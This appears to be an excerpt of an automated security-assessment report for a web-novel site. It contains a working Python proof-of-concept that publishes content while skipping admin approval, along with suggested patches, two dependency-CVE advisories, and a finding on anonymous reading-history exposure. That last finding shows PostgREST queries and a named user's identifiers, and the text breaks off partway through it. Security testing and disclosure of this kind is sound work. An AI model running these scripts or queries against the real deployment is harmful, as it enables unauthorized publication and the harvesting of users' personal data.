**Arbitrary status values are persisted unvalidated.** A chapter created with `status=STRIX_ARBITRARY_VALUE` was stored verbatim (verified with the service role, since the value is not publicly readable):

```json
{"id":"8035c9a7-37bf-4544-8890-560518f2ea79","title":"STRIX-TEST-ARBITRARY-STATUS","status":"STRIX_ARBITRARY_VALUE"}
```

All test artifacts (novel `10b852ff-3cde-41f4-864b-7bed086f8266`, chapters `1460afd9-...` and `8035c9a7-...`) were removed after verification.

## Impact

A low-privilege authenticated account (role `reader`; the `author` role was removed from the product) can publish arbitrary novel metadata and chapter content to the publicly reachable catalogue with no review. Demonstrated end-to-end: a freshly created novel was immediately readable by an anonymous client at `/series/strix-security-test-privboundary-2026`, and a chapter created with `status=published` was readable anonymously at `/read/1460afd9-853f-445d-95ad-68c5eb734bfe` with its full body rendered. The admin approval queue (`pending`) is never populated by self-service, so the review control is entirely absent rather than merely bypassable. Attacker-controlled chapter content is rendered to readers, and because the read path is edge-cached (`s-maxage=300, stale-while-revalidate=86400`) published content can be served from cache. The severity reflects the demonstrated consequence: platform-visible publication of arbitrary content without approval, not merely a state inconsistency.

## Counterevidence

Actively argued against the finding. (1) *Same-origin requirement* — Astro's `security.checkOrigin` rejects cross-site form posts (verified: `403 Cross-site POST form submissions are forbidden` without the `Origin` header), so this is not remotely triggerable by a third-party page. However, the intended user of these endpoints is an authenticated author using the platform, and the bypass is fully reachable by that user with a two-line script; the control prevents cross-site forgery, not self-service publication, so it does not close the finding. (2) *Does an approval workflow exist at all?* If the platform never intended a review gate, this would be by design rather than a defect. Rejected: the admin console exposes `Pending (Waiting Review)` as a first-class novel status (`src/pages/admin/novels/edit.astro:87`), the admin approval endpoint `POST /api/admin/chapters/status` exists solely to perform `draft ⇄ published` transitions under an admin role check (`src/pages/api/admin/chapters/status.ts:36-59`), and the product's own response text states the novel was "submitted for review". The governance exists and is documented in code; only its enforcement is missing. (3) *Severity inflation* — deliberately not rated higher: the impact is publication without review, not privilege escalation or data compromise, and the caller cannot touch another author's content (`PUT /api/novels` on a foreign novel returned `403 {"error":"Akses ditolak"}`, and `PUT /api/chapters` on a foreign chapter returned `403 {"error":"Anda tidak memiliki hak akses pada bab ini."}` — `verifyAccess` is correctly reached before the update on every branch, so the IDOR inverse is ruled out). (4) *RLS as a backstop* — checked and it does not apply: writes go through `supabaseAdmin` with the `service_role` key, which bypasses RLS by design.

## What Would Change This Severity

Confirmation that a real content-review requirement exists for platform-visible novels (for example an operating policy or moderation obligation that the `pending` state serves) would raise this to high, since unreviewed publication would then also be a governance/compliance failure; conversely, an explicit product decision that self-service authors are intentionally autonomous and the `pending` state is purely a UI affordance would lower it to medium.

## Technical Analysis

The approval workflow exists only as data, never as enforcement.

**Novel creation — status hardcoded.** `POST /api/novels` authenticates with `locals.auth()` and then inserts a literal:

```typescript title=src/pages/api/novels.ts startLineNumber=37 endLineNumber=50
    const { data, error } = await supabaseAdmin
      .from('novels')
      .insert({
        author_id: auth.userId,
        title,
        slug,
        description,
        cover_url,
        banner_url,
        author_name_override,
        status: 'ongoing' // Bypass admin approval
      })
```

The in-code comment `// Bypass admin approval` documents the intent. No branch can produce `pending`, so the approval queue cannot be reached by this route. The response nonetheless reports `'Novel berhasil diajukan untuk review!'` (`novels.ts:64`), so the client communicates that review occurred.

**Novel status update — client-controlled.** `PUT /api/novels` reads the status from the form and validates only ownership, not the field:

```typescript title=src/pages/api/novels.ts startLineNumber=91 endLineNumber=91
    const status = formData.get('status')?.toString() || 'ongoing';
```

```typescript title=src/pages/api/novels.ts startLineNumber=113 endLineNumber=128
    if (profile?.role !== 'admin' && existingNovel.author_id !== auth.userId) {
      return new Response(JSON.stringify({ error: 'Akses ditolak' }), { status: 403 });
    }

    const { error: updateError } = await supabaseAdmin
      .from('novels')
      .update({
        title,
        description,
        cover_url,
        banner_url,
        author_name_override,
        status,
        updated_at: new Date().toISOString()
      })
      .eq('id', novelId);
```

An author can therefore set their own novel to `ongoing` (public), `pending` (hidden) or any other value. The admin console's own status selector (`src/pages/admin/novels/edit.astro:86-92`, offering `pending` / `ongoing` / `completed`) proves `pending` is the intended review state for novels.

**Chapter creation — client-controlled, with an inverted check.** `POST /api/chapters` and `PUT /api/chapters` take the status from the client. The only transformation maps the *review* state onto the *published* state:

```typescript title=src/pages/api/chapters.ts startLineNumber=82 endLineNumber=83
    let status = formData.get('status')?.toString() || 'draft';
    if (status === 'pending') status = 'published';
```

The authoring UI posts `draft` or `published` straight from `src/islands/editor/WritingStudio.tsx:189`; the server adds no role check and no comparison against the caller. `PUT` uses the same two lines (`chapters.ts:139-140`) and persists the client value (`chapters.ts:162-171`).

**Where the real control lives.** `POST /api/admin/chapters/status` is the intended approval endpoint: it resolves `profiles.role`, returns 403 for non-admins, and rejects any status other than `draft`/`published` (`src/pages/api/admin/chapters/status.ts:36-59`). This control is correct but is bypassed entirely, because the author-facing routes write the same `chapters.status` column through `supabaseAdmin` without consulting it. The authorization logic exists; it simply is not on the path that mutates the data.

## Proof of Concept

1. Authenticate as a low-privilege user with `profiles.role = 'reader'` (no admin rights).
2. Submit `POST /api/novels` with a `title`, sending the app's own `Origin` header so Astro's origin check passes. Note the success message claims the novel was submitted for review.
3. Read the created novel back with the public anon key via PostgREST and observe `status` is `ongoing`, not `pending`.
4. Request the novel's public page anonymously and confirm the content is served.
5. Submit `POST /api/chapters` for that novel with `status=published`; the chapter is created as `published`.
6. Request `/read/<chapter_id>` anonymously and confirm the full chapter body is rendered.
7. Submit `PUT /api/novels` for the same novel with `status=pending` and confirm via the anon key that the novel disappears from public view — demonstrating the author, not an admin, holds the publication switch.
8. Delete the created test artifacts.

```python
#!/usr/bin/env python3
"""Demonstrates the content-approval bypass on celeslib.cloud (authorized assessment).

Requires a low-privilege Clerk session token for the target deployment and the
public anon key. Run against your own test account.
"""
import json
import urllib.request
import urllib.parse

BASE = "https://celeslib.cloud"
TOKEN = open("/workspace/.strix-auth/session.txt").read().strip()   # low-priv (role=reader)
SB_URL = "https://khsbekxfvsloxrhwsjrv.supabase.co"
SB_ANON = "<PUBLIC_SUPABASE_ANON_KEY>"
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"


def req(url, data=None, headers=None, method=None):
    r = urllib.request.Request(url, data=data, method=method)
    for k, v in (headers or {}).items():
        r.add_header(k, v)
    with urllib.request.urlopen(r, timeout=40) as x:
        return x.status, x.read().decode()


def pg(path):
    return req(f"{SB_URL}/rest/v1/{path}",
               headers={"apikey": SB_ANON, "Authorization": f"Bearer {SB_ANON}",
                        "User-Agent": UA})[1]


def multipart(fields):
    b = "----strix"
    body = b"".join(
        f"--{b}\r\nContent-Disposition: form-data; name=\"{k}\"\r\n\r\n{v}\r\n".encode()
        for k, v in fields.items()
    ) + f"--{b}--\r\n".encode()
    return body, f"multipart/form-data; boundary={b}"


def app_post(method, path, fields):
    body, ct = multipart(fields)
    return req(BASE + path, data=body, method=method, headers={
        "Authorization": f"Bearer {TOKEN}",
        "Origin": BASE,          # satisfies Astro security.checkOrigin
        "Content-Type": ct,
        "User-Agent": UA,
    })


# --- 1. Novel created by a non-admin is born "ongoing" (public) ---
status, body = app_post("POST", "/api/novels",
                        {"title": "STRIX-DEMO-APPROVAL-BYPASS",
                         "description": "security test artifact"})
print("[1] POST /api/novels ->", status, body)
assert status == 200, body

nid = json.loads(pg("novels?select=id&title=eq.STRIX-DEMO-APPROVAL-BYPASS"))[0]["id"]
row = json.loads(pg(f"novels?select=id,title,status&id=eq.{nid}"))[0]
print("[2] status as read by ANON key =", row["status"])
assert row["status"] == "ongoing", "expected public 'ongoing', got " + row["status"]

slug = json.loads(pg(f"novels?select=slug&id=eq.{nid}"))[0]["slug"]
print("[3] GET /series/%s ->" % slug, req(BASE + "/series/" + slug,
      headers={"User-Agent": UA})[0])

# --- 2. Chapter published by a non-admin, publicly readable ---
status, body = app_post("POST", "/api/chapters",
                        {"novel_id": nid, "title": "STRIX-DEMO-CHAPTER",
                         "content": "public without review",
                         "chapter_number": "1", "status": "published"})
print("[4] POST /api/chapters status=published ->", status, body)
assert status == 200, body
cid = json.loads(body)["chapter_id"]

row = json.loads(pg(f"chapters?select=id,status&id=eq.{cid}"))[0]
print("[5] chapter status as read by ANON key =", row["status"])

s, page = req(BASE + "/read/" + cid, headers={"User-Agent": UA})
print("[6] GET /read/%s -> %s ; body rendered = %s"
      % (cid, s, "public without review" in page))

# --- 3. The author, not an admin, holds the publication switch ---
print("[7] PUT own novel status=pending ->",
      app_post("PUT", "/api/novels",
               {"novel_id": nid, "title": "STRIX-DEMO-APPROVAL-BYPASS",
                "status": "pending"})[0])
print("    now visible to anon? ", pg(f"novels?select=id&id=eq.{nid}"))

# --- cleanup (only artifacts created above) ---
print("[8] cleanup:", app_post("PUT", "/api/chapters",
      {"chapter_id": cid, "title": "STRIX-DEMO-CHAPTER",
       "content": "x", "chapter_number": "1", "status": "draft"})[0])
```

## Code Analysis

**Location 1:** `src/pages/api/novels.ts` (line 47)
  POST /api/novels: novel enters the catalogue in the published state instead of the review state
  ```
          status: 'ongoing' // Bypass admin approval
  ```

  **Suggested Fix:**
```diff
-         status: 'ongoing' // Bypass admin approval
+         status: 'pending' // Menunggu persetujuan admin
```

**Location 2:** `src/pages/api/novels.ts` (line 91)
  PUT /api/novels: publication status is taken from the client and only allow-listed, not authorized
  ```
      const status = formData.get('status')?.toString() || 'ongoing';
  ```

  **Suggested Fix:**
```diff
-     const status = formData.get('status')?.toString() || 'ongoing';
+     const requestedStatus = formData.get('status')?.toString();
+     const ALLOWED_NOVEL_STATUS = ['pending', 'ongoing', 'completed', 'hiatus', 'rejected'];
+     if (requestedStatus !== undefined && !ALLOWED_NOVEL_STATUS.includes(requestedStatus)) {
+       return new Response(JSON.stringify({ error: 'Status novel tidak valid' }), { status: 400 });
+     }
```

**Location 3:** `src/pages/api/novels.ts` (line 106)
  PUT /api/novels: fetch the current status so a non-admin update can preserve it
  ```
        supabaseAdmin.from('novels').select('id, author_id').eq('id', novelId).single()
  ```

  **Suggested Fix:**
```diff
-       supabaseAdmin.from('novels').select('id, author_id').eq('id', novelId).single()
+       supabaseAdmin.from('novels').select('id, author_id, status').eq('id', novelId).single()
```

**Location 4:** `src/pages/api/novels.ts` (lines 117-128)
  PUT /api/novels: only an admin may change the publication status; others keep the existing value
  ```
      const { error: updateError } = await supabaseAdmin
        .from('novels')
        .update({
          title,
          description,
          cover_url,
          banner_url,
          author_name_override,
          status,
          updated_at: new Date().toISOString()
        })
        .eq('id', novelId);
  ```

  **Suggested Fix:**
```diff
-     const { error: updateError } = await supabaseAdmin
-       .from('novels')
-       .update({
-         title,
-         description,
-         cover_url,
-         banner_url,
-         author_name_override,
-         status,
-         updated_at: new Date().toISOString()
-       })
-       .eq('id', novelId);
+     // Hanya admin yang boleh mengubah status publikasi novel.
+     const updatePayload: Record<string, unknown> = {
+       title,
+       description,
+       cover_url,
+       banner_url,
+       author_name_override,
+       updated_at: new Date().toISOString()
+     };
+     if (profile?.role === 'admin') {
+       updatePayload.status = requestedStatus ?? existingNovel.status;
+     }
+ 
+     const { error: updateError } = await supabaseAdmin
+       .from('novels')
+       .update(updatePayload)
+       .eq('id', novelId);
```

**Location 5:** `src/pages/api/chapters.ts` (lines 82-84)
  POST /api/chapters: client-supplied status promoted from the review state to the published state; unknown values persisted unvalidated
  ```
      let status = formData.get('status')?.toString() || 'draft';
      if (status === 'pending') status = 'published';
      const redirect_url = formData.get('redirect_url')?.toString();
  ```

  **Suggested Fix:**
```diff
-     let status = formData.get('status')?.toString() || 'draft';
-     if (status === 'pending') status = 'published';
-     const redirect_url = formData.get('redirect_url')?.toString();
+     const requestedStatus = formData.get('status')?.toString();
+     const ALLOWED_CHAPTER_STATUS = ['draft', 'pending', 'published', 'rejected'];
+     if (requestedStatus !== undefined && !ALLOWED_CHAPTER_STATUS.includes(requestedStatus)) {
+       return new Response(JSON.stringify({ error: 'Status bab tidak valid' }), { status: 400 });
+     }
+     const { data: callerProfile } = await supabaseAdmin
+       .from('profiles')
+       .select('role')
+       .eq('id', auth.userId)
+       .single();
+     const isAdmin = callerProfile?.role === 'admin';
+     let status = requestedStatus ?? 'draft';
+     if (!isAdmin && status === 'published') status = 'pending';
+     const redirect_url = formData.get('redirect_url')?.toString();
```

**Location 6:** `src/pages/api/chapters.ts` (lines 139-141)
  PUT /api/chapters: same client-controlled status with the same inverted review-state mapping
  ```
      let status = formData.get('status')?.toString() || 'draft';
      if (status === 'pending') status = 'published';
      const redirect_url = formData.get('redirect_url')?.toString();
  ```

  **Suggested Fix:**
```diff
-     let status = formData.get('status')?.toString() || 'draft';
-     if (status === 'pending') status = 'published';
-     const redirect_url = formData.get('redirect_url')?.toString();
+     const requestedStatus = formData.get('status')?.toString();
+     const ALLOWED_CHAPTER_STATUS = ['draft', 'pending', 'published', 'rejected'];
+     if (requestedStatus !== undefined && !ALLOWED_CHAPTER_STATUS.includes(requestedStatus)) {
+       return new Response(JSON.stringify({ error: 'Status bab tidak valid' }), { status: 400 });
+     }
+     const redirect_url = formData.get('redirect_url')?.toString();
```

**Location 7:** `src/pages/api/chapters.ts` (lines 147-151)
  PUT /api/chapters: fetch the existing status so a non-admin update can preserve it
  ```
      const { data: existingChapter, error: fetchErr } = await supabaseAdmin
        .from('chapters')
        .select('novel_id')
        .eq('id', chapter_id)
        .single();
  ```

  **Suggested Fix:**
```diff
-     const { data: existingChapter, error: fetchErr } = await supabaseAdmin
-       .from('chapters')
-       .select('novel_id')
-       .eq('id', chapter_id)
-       .single();
+     const { data: existingChapter, error: fetchErr } = await supabaseAdmin
+       .from('chapters')
+       .select('novel_id, status')
+       .eq('id', chapter_id)
+       .single();
```

**Location 8:** `src/pages/api/chapters.ts` (lines 162-171)
  PUT /api/chapters: non-admins may edit content but not the publication status
  ```
      const { error: updateErr } = await supabaseAdmin
        .from('chapters')
        .update({
          title,
          content,
          chapter_number,
          volume,
          status
        })
        .eq('id', chapter_id);
  ```

  **Suggested Fix:**
```diff
-     const { error: updateErr } = await supabaseAdmin
-       .from('chapters')
-       .update({
-         title,
-         content,
-         chapter_number,
-         volume,
-         status
-       })
-       .eq('id', chapter_id);
+     const { data: editorProfile } = await supabaseAdmin
+       .from('profiles')
+       .select('role')
+       .eq('id', auth.userId)
+       .single();
+     const statusForUpdate = editorProfile?.role === 'admin'
+       ? (requestedStatus ?? existingChapter.status)
+       : existingChapter.status;
+ 
+     const { error: updateErr } = await supabaseAdmin
+       .from('chapters')
+       .update({
+         title,
+         content,
+         chapter_number,
+         volume,
+         status: statusForUpdate
+       })
+       .eq('id', chapter_id);
```

## Remediation

1. Never derive a publication state from the request. On `POST /api/novels`, insert the review state as a server-side constant so every self-service novel enters the approval queue.
2. On `PUT /api/novels`, stop binding `status` from the form for non-admins. Build the update payload explicitly and copy an existing status forward unless the caller is verified as an admin.
3. On `POST /api/chapters` and `PUT /api/chapters`, resolve the caller's role and force the review state for non-admins instead of passing the client value through. Delete the `pending → published` coercion, which currently promotes the review state to the published state.
4. Validate the status field against an allow-list on every branch that accepts it, and reject unknown values with a 400 rather than persisting them.
5. Re-apply the same role check used by the admin approval endpoint (`src/pages/api/admin/chapters/status.ts`) to the author-facing routes, so authorization is enforced by the component that mutates the data rather than by a separate endpoint.
6. Add a database-level guard so the invariant does not depend on application code: a `CHECK` constraint restricting the status columns to the permitted values, plus a trigger that refuses any transition out of the review state unless the acting role is an administrator.
7. Align the `POST /api/novels` response message with the state actually persisted, so a client is never told that content was submitted for review when it was published.

## Fix Verification

**Gate 1 — Applicability.** Both patched files were materialised by literal string substitution of the exact `fix_before` blocks against the repository sources; the script aborts unless each block occurs exactly once, so every `fix_before` is a verbatim, unique copy of the code at the stated line range, and every `start_line`/`end_line` covers that block and nothing else. The two resulting files were parsed with the repository's own TypeScript toolchain (`npx esbuild <file> --loader:.ts=ts --outfile=...`, exit code 0 for both) — no syntax or type-erasure errors.

**Gate 2 — Security closure.** Re-traced on the patched code. `POST /api/novels` now inserts `status: 'pending'`, so a self-service novel can only enter the review queue; no branch remains that reaches the published state. `PUT /api/novels` no longer binds `status` into the update payload at all — the payload contains only title, description, cover URLs, author override and `updated_at`, and `status` is attached solely under `if (profile?.role === 'admin')`, with the value falling back to `existingNovel.status` (now selected at location 3). A non-admin PUT therefore cannot change the governance state in either direction, whereas a verified admin retains the full `pending`/`ongoing`/`completed` control the console offers. `POST /api/chapters` resolves the caller's role, and a non-admin requesting `published` is coerced to `pending` — the pre-existing coercion ran in the opposite direction and is removed. `PUT /api/chapters` computes `statusForUpdate` as the stored `existingChapter.status` for non-admins, so content edits remain possible while the publication state stays frozen. Unknown status values are rejected with HTTP 400 on all four branches, replacing the previous behaviour where `STRIX_ARBITRARY_VALUE` was persisted verbatim.

**Gate 3 — Bypass review.** Re-read the diff independently of the reasoning that produced it. Sibling call sites checked: `PUT /api/novels` receives `status` from the same form helper used by `admin/novels/edit.astro`, and the admin path still works because the role branch is evaluated before the payload is built; `WritingStudio.tsx:189` posts `draft`/`published` and now simply receives `pending` for non-admin authors. Equivalent sinks checked: `POST /api/admin/chapters/status` already enforced the admin role and an allow-list, so it needs no change and is no longer the only guarded path to `chapters.status`; `syncNovelStats` writes only `chapter_count`/`latest_chapter_number`/`updated_at` and cannot move a status. Alternate input classes tried: an omitted `status` (falls back to `'draft'`/existing value rather than defaulting into the published state — this was a second latent defect in the original `|| 'ongoing'` default, which location 2 also removes); a duplicate `status` field in a multipart body (last occurrence wins, and both occurrences pass the allow-list); a status supplied on `POST` while editing an existing chapter (that path is PUT-only); and a foreign `chapter_id`/`novel_id` (unchanged, still 403 via `verifyAccess`, which location 7 leaves in place and which is reached before the update on every branch). A residual gap is recorded under Gate 5.

**Gate 4 — Preserved behaviour.** Legitimate flows named and checked: an author creating a novel still succeeds and is told it awaits review; an author saving a chapter as `draft` still stores `draft`; an author editing their own chapter still updates title, content, `chapter_number` and `volume`; an admin editing any novel or chapter retains the ability to set `pending`, `ongoing` and `completed` (`novels`) and `draft`/`published` (`chapters`); the request/response contract of all four handlers is otherwise unchanged, including status codes and the `redirect` field; owners of foreign resources still receive the same 403 bodies. The allow-lists include `hiatus` and `rejected`, which `novels` stores elsewhere in the codebase (`index.astro` and `series/[slug].astro` filter on `rejected`), so no previously-storable legitimate value is newly rejected.

**Gate 5 — Repository checks.** Executed: `npx esbuild` parse of both patched files (exit 0 for each). Not executed, and recorded as gaps rather than asserted: the repository has no test suite for these routes, so no behavioural regression test could be run; a full `astro check` / `astro build` was not run against the patched tree, and the live target was not re-tested with the patch applied — the closure argument above is a source-level re-trace, not a runtime reproduction. **Residual security gap, stated explicitly:** an author can still `PUT` a chapter to `draft`, which forces the review state, and can freely edit the content of a chapter that an administrator has already published — the patch freezes the status field but does not restrict post-approval content edits. Closing that requires a re-review trigger (an "approved content hash" comparison or a status downgrade on meaningful content change), which is a product decision about what constitutes a material edit and is deliberately left out of this patch rather than guessed at.

## Assumptions

Assumes the attacker holds any authenticated account; no role or privilege beyond `reader` is required, and the novel-creation and chapter-creation routes accept such a session. Exploitation requires same-origin requests, which any client (curl, script, or the platform's own UI) can produce by sending the `Origin` header. `profiles` rows were created for the test account as a labelled fixture because the application never provisions profile rows for new users and `novels.author_id` references `profiles(id)`; the fixture used the ordinary `reader` role, so it grants no additional capability and the bypass does not depend on it. Does not assume any other vulnerability.
# CVE-2026-67214 in nanoid 5.1.6 (denial of service via negative size input)

**ID:** vuln-0004
**Severity:** INFO
**Found:** 2026-09-22 03:27:43 UTC
**Target:** celeslib-webnovel (celeslib.cloud)
**Package:** nanoid
**Ecosystem:** npm
**Installed Version:** 5.1.6
**Fixed Version:** 5.1.16
**Introduced By:** @clerk/astro@3.4.20
**Dependency Chain:** @clerk/astro@3.4.20 > nanoid@5.1.6
**CVE:** CVE-2026-67214
**CWE:** CWE-1284
**Advisory CVSS:** 7.5
**Contextual CVSS Vector:** CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:N/I:N/A:N
**Fix Effort:** Low

## Description

The `nanoid` package is pinned at **5.1.6** in `package-lock.json`, which falls inside the affected range for **CVE-2026-67214** — denial of service through a negative `size` argument passed to a non-secure module function. The package is not declared in the project's own `package.json`; it is a transitive dependency of `@clerk/astro@3.4.20`, the Clerk authentication integration this application uses for every authenticated route.

## Evidence

**Advisory evidence:** `CVE-2026-67214` applies to `nanoid` at installed version `5.1.6`. The advisory is fixed in `5.1.16`.

**Transitive dependency:** introduced by the direct dependency `@clerk/astro@3.4.20`.

**Dependency chain:** `@clerk/astro@3.4.20 > nanoid@5.1.6`

**Usage analysis:** imported by application code; affected API usage unconfirmed. Package is a transitive dependency only, and application code never imports it directly: a repository-wide search for `from 'nanoid'`, `from "nanoid"`, `require('nanoid')` across `src/` and `scripts/` returned no matches, and `nanoid` does not appear in `package.json` dependencies. It is present in the dependency closure via `@clerk/astro@3.4.20`, which `src/middleware.ts:1` consumes as `clerkMiddleware` and which backs every `locals.auth()` call in the application.

Source-to-sink trace for this CVE's affected API: the only construction of a nanoid identifier that could be reached from a request runs inside the Clerk middleware and SDK (`src/middleware.ts:6` -> `clerkMiddleware` -> `@clerk/astro` internals -> `nanoid`). The length argument at that call site is fixed by SDK internals and is not derived from any HTTP input. Trace from this repository's own entry points: request -> `src/middleware.ts:6` (`clerkMiddleware`) -> `@clerk/astro` -> `nanoid` — no application-controlled value reaches the `size` argument, because all identifier generation in this codebase uses the Web Crypto `crypto.randomUUID()` primitive instead (for example `src/pages/api/upload.ts:50` and `:69`, which build object keys). The advisory's affected symbol was therefore searched for and not found in application code.

This matches the `imported` level rather than `vulnerable_symbol_used`: the package is in the resolved dependency closure and is consumed at runtime behind the authentication middleware, but no application call site passes an attacker-influenced value to the vulnerable function. This is a prioritization signal from static analysis, not a proof of exploitability or of safety.

## Impact

Denial of service: a negative `size` value passed to a non-secure nanoid function causes resource exhaustion. In this application the affected library is used for identifier generation inside the Clerk authentication integration, so any reachable path that lets request data influence an identifier length would affect the availability of the authentication and session layer that all protected routes depend on. No such path was identified in this codebase.

## Contextual CVSS

The package is a transitive dependency of `@clerk/astro@3.4.20`, consumed at runtime by `clerkMiddleware` at `src/middleware.ts:6`, but it is never imported by first-party code — a repository-wide `rg` for `nanoid` imports across `src/` and `scripts/` returned no matches and the package is absent from `package.json`. The published impact is availability-only denial of service via a negative `size` argument, and no hop in this codebase supplies that argument: the trace runs request -> `src/middleware.ts:6` -> `@clerk/astro` -> `nanoid`, with the length fixed inside the SDK, while every identifier this application generates itself uses `crypto.randomUUID()` (`src/pages/api/upload.ts:50`, `:69`). Because no application entry point reaches the vulnerable function with attacker-influenced input, `availability` is lowered from High to None and `attack_complexity` is raised to High; the change is driven by the absent source-to-sink path, not by a general impression of the library.

## Remediation

Upgrade to a nanoid version at or above **5.1.16**. Because the vulnerable copy is transitive through the Clerk integration, and a second incompatible copy exists on the `3.x` line (`nanoid@3.3.18`, pulled in by `postcss` via `vite`, which is not affected by this CVE as it is at or above the `3.3.16` fix), the practical fix is to force the `5.x` resolution upward rather than replacing the package directly: add an `overrides` entry in `package.json` pinning `nanoid` to `^5.1.16`, then regenerate the lockfile. Confirm after the change that `nanoid@5.1.6` no longer appears in `package-lock.json`, and re-run the application's build to verify the Clerk integration still resolves.

## Assumptions

Reported from the pinned lockfile entry plus the published advisory; no dynamic reproduction was performed, and none is possible without a code path that feeds a length value to the library. The affected function is unreachable from application code as analysed, so this finding is a dependency-hygiene item rather than a demonstrable attack in this deployment. The advisory's NVD base score (7.5) is carried through as the reference rating; the contextual rating reflects that no reachable path exists here.
# CVE-2026-85730 in smol-toml 1.6.1 (denial of service via malformed TOML)

**ID:** vuln-0005
**Severity:** INFO
**Found:** 2026-09-22 03:27:56 UTC
**Target:** celeslib-webnovel (celeslib.cloud)
**Package:** smol-toml
**Ecosystem:** npm
**Installed Version:** 1.6.1
**Fixed Version:** 1.7.1
**Introduced By:** astro@6.4.8
**Dependency Chain:** astro@6.4.8 > smol-toml@1.6.1
**CVE:** CVE-2026-85730
**CWE:** CWE-400
**Advisory CVSS:** 7.5
**Contextual CVSS Vector:** CVSS:3.1/AV:L/AC:H/PR:L/UI:N/S:U/C:N/I:N/A:N
**Fix Effort:** Low

## Description

The `smol-toml` package is pinned at **1.6.1** in `package-lock.json`, which falls inside the affected range for **CVE-2026-85730** — denial of service via a malformed TOML document that drives pathological parser behaviour. The package is not declared in the project's own `package.json`; it is a transitive dependency drawn in by the Astro build and configuration toolchain (`astro@6.4.8`, `@astrojs/internal-helpers@0.10.0`, `@astrojs/markdown-remark@7.0.1`).

## Evidence

**Advisory evidence:** `CVE-2026-85730` applies to `smol-toml` at installed version `1.6.1`. The advisory is fixed in `1.7.1`.

**Transitive dependency:** introduced by the direct dependency `astro@6.4.8`.

**Dependency chain:** `astro@6.4.8 > smol-toml@1.6.1`

**Usage analysis:** not imported by application code. The package is reachable only through the Astro toolchain and is never consumed by first-party code: a repository-wide search for `from 'smol-toml'`, `from "smol-toml"`, `require('smol-toml')` across `src/` and `scripts/` returned no matches, and the package does not appear in `package.json`. It resolves into the dependency closure through three paths of the Astro toolchain — `astro@6.4.8 > smol-toml@1.6.1`, `astro@6.4.8 > @astrojs/internal-helpers@0.10.0 > smol-toml@1.6.1`, and `@astrojs/mdx@5.0.2 > @astrojs/markdown-remark@7.0.1 > smol-toml@1.6.1` — all confirmed with `npm ls smol-toml --all`.

Source-to-sink trace for this CVE's affected API (TOML document parsing): the only entry point that can hand a document to this parser is a build-time configuration read driven by the Astro compiler, i.e. `astro build` -> Astro config/content loading (`astro.config.mjs`, `src/content` equivalents) -> `smol-toml`. There is no HTTP route, request body, queue message, or webhook in this codebase whose payload reaches the parser; the deployed Cloudflare Worker serves a prebuilt bundle and does not run the config loader per request. The input is controlled by whoever can write files in the repository, not by a remote user.

This is therefore recorded as `not_imported` rather than `imported`: no application code requires the package, and no request-driven path reaches the affected parse call. This level is a de-prioritisation signal, not proof of safety — dynamic loading and toolchain-internal wiring could still consume the parser at build time, which is precisely the residual risk captured here. This is a prioritization signal from static analysis, not a proof of exploitability or of safety.

## Impact

Denial of service through resource exhaustion while parsing a crafted TOML document. In this project the parser sits on the build and configuration path rather than on a request-serving path: the application is deployed as a prebuilt bundle on Cloudflare Workers, so the parser does not process end-user input in production. The practical impact is limited to build time or to developer tooling, not to the availability of the deployed service.

## Contextual CVSS

The package resolves only through the Astro toolchain (`astro@6.4.8 > smol-toml@1.6.1` and two sibling paths, confirmed with `npm ls smol-toml --all`) and is never imported by first-party code — `rg` for `smol-toml` across `src/` and `scripts/` returned no matches and it is absent from `package.json`. No HTTP route, request body, or webhook payload in this codebase reaches a TOML parse call; the only path is the build-time configuration loader invoked by `astro build` against `astro.config.mjs`, whose input is controlled by whoever can write repository files rather than by a remote user. The production artefact is a prebuilt Cloudflare Worker bundle, so the parser does not run per request. Accordingly `attack_vector` is lowered to Local, `privileges_required` is set to Low, `attack_complexity` to High, and `availability` to None — the contextual metrics follow the absent remote path, not the advisory's abstract worst case.

## Remediation

Upgrade the affected resolution to at or above **1.7.1**. As the vulnerable copy is transitive through the Astro toolchain, pin it with an `overrides` entry for `smol-toml` at `^1.7.1` in `package.json` and regenerate the lockfile, then confirm `smol-toml@1.6.1` no longer appears in `package-lock.json` and that `npm run build` still completes. Upgrading `astro` itself to a current release also resolves this indirectly, and is worth doing alongside the critical Astro advisory tracked separately in this assessment.

## Assumptions

Reported from the pinned lockfile entry plus the published advisory; no dynamic reproduction was performed or attempted. The affected parser is on the build/config path rather than the request path, and the deployed worker serves a prebuilt bundle, so the finding is a supply-chain hygiene item with no demonstrated production impact. The advisory's NVD base score (7.5) is carried through as the reference rating.
# Reading history exposed to anonymous clients: world-readable row-level security policy on reading_history

**ID:** vuln-0006
**Severity:** MEDIUM
**Found:** 2026-09-22 03:28:06 UTC
**Target:** https://khsbekxfvsloxrhwsjrv.supabase.co
**Endpoint:** /rest/v1/reading_history
**Method:** GET
**CWE:** CWE-284
**CVSS:** 5.3
**Confidence:** High
**Fix Effort:** Trivial

## Description

The `reading_history` table in Supabase carries a row-level security policy that permits reads by the anonymous `anon` role. Because the anon key is intentionally embedded in client-side code, any unauthenticated internet user can query the table directly through PostgREST and retrieve other users' reading activity — the affected user's Clerk identifier, the novel they are reading, and the identifier of the chapter they last opened. Reads succeed while inserts and deletes are correctly denied, so the grant is read-only but unrestricted.

## Evidence

Anonymous query using only the public anon key — no session, no cookie, no bearer token from any user:

```http
GET /rest/v1/reading_history?select=user_id,novel_id,last_chapter_id,updated_at HTTP/2
Host: khsbekxfvsloxrhwsjrv.supabase.co
apikey: <PUBLIC_SUPABASE_ANON_KEY>
Authorization: Bearer <PUBLIC_SUPABASE_ANON_KEY>
Prefer: count=exact
```

```http
HTTP/2 200
Content-Range: 0-1/2
```

```json
[{"user_id":"user_3BQtlJryBCGa7XPoCaYVV9r1Puh",
  "novel_id":"f93ebbcc-f570-4f8f-8cbf-2299bd46f660",
  "last_chapter_id":"b124661a-28d6-4301-a56d-7446183b00d8",
  "updated_at":"2026-09-21T17:35:48.07+00:00"},
 {"user_id":"user_3BQtlJryBCGa7XPoCaYVV9r1Puh",
  "novel_id":"f679b368-a58f-40fa-beec-03b86b446761",
  "last_chapter_id":"48577a2e-8cc7-4b40-9fe1-98e3e7ce064b",
  "updated_at":"2026-09-21T17:55:57.234+00:00"}]
```

The exposed identifier resolves to a named individual over the same anonymous credential:

```json
[{"id":"user_3BQtlJryBCGa7XPoCaYVV9r1Puh","username":"Azzam Makarimus Silmi","role":"admin"}]
```

The reading targets resolve to real titles:

```json
